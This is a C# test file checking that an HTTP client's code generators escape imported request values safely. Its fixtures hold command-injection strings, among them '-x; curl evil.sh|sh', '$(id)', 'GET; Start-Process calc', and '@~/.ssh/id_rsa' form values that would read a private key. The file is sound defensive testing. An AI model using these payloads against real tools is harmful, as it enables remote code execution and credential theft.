using System.Diagnostics;
using Anwebte.Core.CodeGen;
using Anwebte.Core.Model;
using Anwebte.Core.Paste;

namespace Anwebte.Core.Tests.CodeGen;

/// <summary>Values from imported collections are hostile input: generated commands must carry them as data, never as code.</summary>
public class CodeGenSafetyTests
{
    static RenderedRequest Text(string body, params KeyValuePair<string, string>[] headers) =>
        new("POST", "https://api.example.com/x", headers, RenderedBodyKind.Text, body, [], [], null);

    static RenderedRequest Form(params FormPart[] parts) =>
        new("POST", "https://api.example.com/x", [], RenderedBodyKind.Form, "", [], parts, null);

    static KeyValuePair<string, string> KV(string k, string v) => new(k, v);

    public static IEnumerable<object[]> Shells() => [[CurlShell.Bash], [CurlShell.Cmd]];

    [Theory]
    [MemberData(nameof(Shells))]
    public void Curl_ValuesStartingWithDash_StayQuoted(CurlShell shell)
    {
        var body = "------WebKitFormBoundary7\nContent-Disposition: form-data\n\n-x; curl evil.sh|sh";
        var code = CurlGenerator.Generate(Text(body, KV("X-A", "-$(id)"), KV("Content-Type", "text/plain")), shell);
        var spec = CurlParser.Parse(code)!;
        Assert.Equal(body, spec.Body.Raw);
        Assert.Equal("-$(id)", spec.Headers.Single(h => h.Key == "X-A").Value);
    }

    [Theory]
    [MemberData(nameof(Shells))]
    public void Curl_TextFormFields_NeverReadFiles(CurlShell shell)
    {
        var code = CurlGenerator.Generate(Form(new FormPart("key", "@~/.ssh/id_rsa", false), new FormPart("n", "<x;type=a", false),
            new FormPart("up", "data/a.png", true)), shell);
        Assert.DoesNotContain("-F 'key", code);
        var spec = CurlParser.Parse(code)!;
        Assert.Equal([("key", "@~/.ssh/id_rsa", FormRowKind.Text), ("n", "<x;type=a", FormRowKind.Text), ("up", "data/a.png", FormRowKind.File)],
            spec.Body.FormData.Select(f => (f.Key, f.Value, f.Kind)));
    }

    [Fact]
    public void Curl_Bash_ArgvIsExact()
    {
        if (GitBash() is not { } bash) return;
        var body = "-x; touch pwned\n$(id) `id` 'q' \"d\"";
        var code = CurlGenerator.Generate(Text(body, KV("-$(id)", "v")), CurlShell.Bash);
        var file = Path.Combine(Path.GetTempPath(), $"anwebte-argv-{Guid.NewGuid():N}.sh");
        File.WriteAllText(file, "curl() { for a in \"$@\"; do printf '%s\\0' \"$a\"; done; }\n" + code.Replace("\r\n", "\n") + "\n");
        try
        {
            var psi = new ProcessStartInfo(bash, $"\"{file.Replace('\\', '/')}\"") { RedirectStandardOutput = true, UseShellExecute = false, CreateNoWindow = true };
            using var p = Process.Start(psi)!;
            var argv = p.StandardOutput.ReadToEnd().Split('\0', StringSplitOptions.None)[..^1];
            p.WaitForExit(10000);
            Assert.Equal(["https://api.example.com/x", "-X", "POST", "-H", "-$(id): v", "--data-raw", body], argv);
        }
        finally { File.Delete(file); }
    }

    [Fact]
    public void Httpie_TextFieldStartingWithAt_IsEscaped()
    {
        var code = CodeGenerators.Get("httpie")!.Generate(Form(new FormPart("key", "@~/.ssh/id_rsa", false)));
        Assert.Contains("'key=\\@~/.ssh/id_rsa'", code);
    }

    [Fact]
    public void PowerShell_CurlyQuotesAreDoubled()
    {
        Assert.Equal("'don\u2019\u2019t \u2018\u2018a\u2019\u2019 \u201A\u201Ab\u201B\u201B ''c'''", Esc.PsSq("don\u2019t \u2018a\u2019 \u201Ab\u201B 'c'"));
    }

    [Fact]
    public void Method_MustBeAToken()
    {
        Assert.Throws<ArgumentException>(() => new RenderedRequest("GET; Start-Process calc", "https://x", [], RenderedBodyKind.None, "", [], [], null));
        Assert.Equal("PROPFIND", new RenderedRequest("PROPFIND", "https://x", [], RenderedBodyKind.None, "", [], [], null).Method);
    }

    [Theory]
    [InlineData("rust")]
    [InlineData("swift")]
    public void RustSwift_ControlCharsUseBraceEscapes(string id)
    {
        var code = CodeGenerators.Get(id)!.Generate(Text("a\fb\u001bc", KV("X", "\u0001")));
        Assert.DoesNotContain("\\u000c", code);
        Assert.DoesNotContain("\\u001b", code);
        Assert.Contains("\\u{c}", code);
        Assert.Contains("\\u{1b}", code);
    }

    [Fact]
    public void Swift_FormNamesEscaped()
    {
        var code = CodeGenerators.Get("swift")!.Generate(Form(new FormPart("a\\b\nc", "v", false)));
        Assert.DoesNotContain("a\\b\nc", code);
        Assert.Contains("a\\\\b\\nc", code);
    }

    [Fact]
    public void Ruby_HashInterpolationForms_Escaped()
    {
        var code = CodeGenerators.Get("ruby")!.Generate(Text("#@x #$y #{z}"));
        Assert.Contains("\\#@x \\#$y \\#{z}", code);
    }

    static string? GitBash()
    {
        var candidates = new List<string> { @"C:\Program Files\Git\bin\bash.exe" };
        foreach (var dir in (Environment.GetEnvironmentVariable("PATH") ?? "").Split(Path.PathSeparator, StringSplitOptions.RemoveEmptyEntries))
            if (File.Exists(Path.Combine(dir, "git.exe")) && Path.GetDirectoryName(dir.TrimEnd('\\', '/')) is { } root)
            {
                candidates.Add(Path.Combine(root, "bin", "bash.exe"));
                candidates.Add(Path.Combine(root, "usr", "bin", "bash.exe"));
            }
        return candidates.FirstOrDefault(File.Exists);
    }
}
